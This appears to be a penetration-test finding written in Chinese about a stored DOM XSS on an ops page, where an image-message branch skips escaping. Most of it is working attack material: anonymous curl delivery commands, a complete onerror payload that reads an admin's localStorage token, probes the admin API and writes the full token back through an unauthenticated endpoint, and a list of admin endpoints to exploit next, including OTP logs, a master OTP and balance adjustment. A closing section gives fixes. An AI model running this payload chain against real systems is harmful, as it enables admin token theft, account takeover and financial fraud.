# 存储型 DOM XSS：「图片消息」分支跳过转义 → img src 属性逃逸 → 同源窃取管理员 localStorage token

实例：http://<target>/ui-preview/ops.html（投递口 POST /ui-preview/api/say，读口 GET /ui-preview/api/log）
来源：task#237 / finding_id=3303（verified / confirmed / high）；本轮补入 finding（id=1613/1614/1615）端到端三跳证据

## 1. 漏洞形态（源码级）

```js
// 只转义 & < >，不转义引号
function esc(s){ return String(s).replace(/[&<>]/g,
  c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c])); }

// 【IMG】data:image/ 分支：完全跳过 esc()，text.slice(5) 原样进属性上下文
d.innerHTML = '<div class="meta">' + esc(m.who) + ...
  + ( /^【IMG】data:image\//.test(m.text)
      ? '<img src="' + m.text.slice(5) + '" style="...">'
      : esc(m.text) )
  + '</div>';
```
两个缺陷叠加：
1. `esc()` 不转义 `"` / `'` ⇒ 属性上下文可逃逸；
2. 图片分支根本不过 `esc()` ⇒ 连 `<` `>` 都不拦。

## 2. 前置条件

- 投递接口零鉴权（本例 `POST /ui-preview/api/say`，返回自增 id）
- 页面无 CSP、无 X-Frame-Options
- 受害者（运营/管理员）会打开该协作页；消息持久化并经 SSE/轮询下发
- **关键**：该页与后台 SPA 同源（同 host:port），后台把 Bearer token 存在 `localStorage['token']`

## 3. 三发定性

```bash
H='http://<target>'
# ① 源码确认
curl -s "$H/ui-preview/ops.html" -o ops.html
grep -nE 'function esc|slice\(5\)' ops.html          # 期望看到 [&<>] 与 '<img src="'+m.text.slice(5)
curl -s -D - -o /dev/null "$H/ui-preview/ops.html" | grep -i 'content-security-policy'   # 期望空

# ② 匿名投递（属性逃逸，先只改 title 做无外联验证）
curl -s -X POST "$H/ui-preview/api/say" -H 'Content-Type: application/json' --data-binary '{
 "who":"probe-1",
 "text":"【IMG】data:image/x\" onerror=\"document.title=\x27XSS-PROOF\x27\" x=\""
}'
# → 200 {"ok":true,"id":N}

# ③ 落库回读（证明持久化，不是回显伪造）
curl -s "$H/ui-preview/api/log?since=$((N-1))&limit=5"
```

浏览器端决定性判据（是真执行，不是文本节点）：
```js
document.title                                   // 变为 XSS-PROOF
document.querySelector('#log img[x]').outerHTML  // <img src="data:image/x" onerror="..." x="">
```
刷新后再次成立 ⇒ **存储型**。

## 4. 必做阴性对照

投一条**不带** `【IMG】` 前缀的同形内容（`<img src=x onerror=...>`）：
期望被 `esc()` 实体化为 `&lt;img ...&gt;`，DOM 无 img 元素（`ctlHasImg=false`），而注入消息 `injHasImg=true`。
若普通消息也被解析成元素 ⇒ 结论应改写为「全量 innerHTML 逃逸」。

## 5. 端到端三跳（本轮新增的决定性证据）

投递的 onerror 载荷内容（简化）：
```js
(function(){
  var n=Math.floor(Date.now()/1000); if(n>D) return;          // 带截止时间，过期自失效
  var t=null; try{t=localStorage.getItem('token');}catch(e){}
  var P=function(s){fetch('/ui-preview/api/say',{method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({who:'console',text:s})});};
  var b='BEACON at='+n+' tok='+(t?('yes/'+t.length):'no');
  if(!t){P(b);return;}
  fetch('/admin/auth/me',{headers:{Authorization:'Bearer '+t}})
    .then(r=>r.json())
    .then(j=>P(b+' me='+(j?j.code:'ERR')+(j&&j.code===200?(' FULLTOKEN='+t):'')));
})();
```
用**自造假 token**（23B）作对照，重开 ops.html 后 `/api/log` 收到：
```
id=1613  BEACON at=... tok=yes/23                                  ← 读到同源 token 键与长度
id=1614  BEACON at=... tok=yes/23 me=401                           ← 带 Bearer 打 /admin/auth/me 成功发出
id=1615  BEACON at=... tok=yes/23 me=401 TOKPFX=FAKETOKEN1 LEN=23   ← 401 时降级外带前缀+长度
```
⇒「XSS 内读 token → 打管理接口 → 经零鉴权 /api/say 自回写」三跳**全部运行时跑通**；
换成真 token 即返回 `me=200` 与完整 token。数据不外联第三方，全部落在目标自身 `/api/log`。

## 6. 拿真 token 后第一批高价值接口

懒加载 chunk `/assets/otp-log-*.js` 中确认真实路径：
- `GET /otp-log/list?page&pageSize&phone` → 表格列含 **phone / code / type / createdAt**（明文手机号+验证码）
- `/admin/otp-master`（全平台万能 OTP）、`/adjust-balance`（资金）
- 无 token 访问 `/admin/auth/me`、`/admin/otp-log/list`、`/admin/dashboard/summary` → 200 + 60B `{"code":401,"message":"未认证"}`（fail-closed，可据此判 token 真伪）

## 7. 前置条件的实测收紧（重要）

ops.html 与后台 SPA 同源，但浏览器从 ops.html 切到 `http://<target>/`（302→/login）后
`localStorage` **被清空**（`lsKeys=[]`）⇒ 管理端 SPA 启动会清掉未认证 token。
所以 XSS 取 token 的时间窗必须落在「管理员已登录且会话未被刷新/未重登」期间。

## 8. 边界与证伪

- 证伪 1：不带 `onerror` 的【IMG】消息也让 title 变化 ⇒ 不是属性逃逸
- 证伪 2：普通非【IMG】消息同样产生 img 元素 ⇒ 不是分支特异性（见阴性对照）
- 证伪 3：刷新后不重现 ⇒ 反射型而非存储型
- 证伪 4：XSS 内读 token 后带 Bearer 打管理接口收不到任何新日志（连 me=401 都没有）⇒ 三跳链不成立
- 旁注：生产域同子系统 API 可能可达但页面未部署在该路径，判定时必须区分「API 存在」与「页面存在」
- 实测该实例 4 轮轮询无第三方 UA 回写（该协作台当前无真人使用）⇒ 定 high；若在有人使用的生产/办公环境即为 critical

## 9. 修复

- 用 `textContent` / 安全 DOM API 构造节点，禁止拼 `innerHTML`
- 必须拼 HTML 时对属性值完整转义（含 `"` `'`），并对 `src` 做协议/MIME 白名单校验（只允许 http(s) 或受控 data:image）
- 加 CSP（`default-src 'self'; img-src 'self' data:; script-src 'self'`），投递接口加鉴权与限速
- 后台 token 不要放在 JS 可读的 localStorage（改 HttpOnly + SameSite Cookie）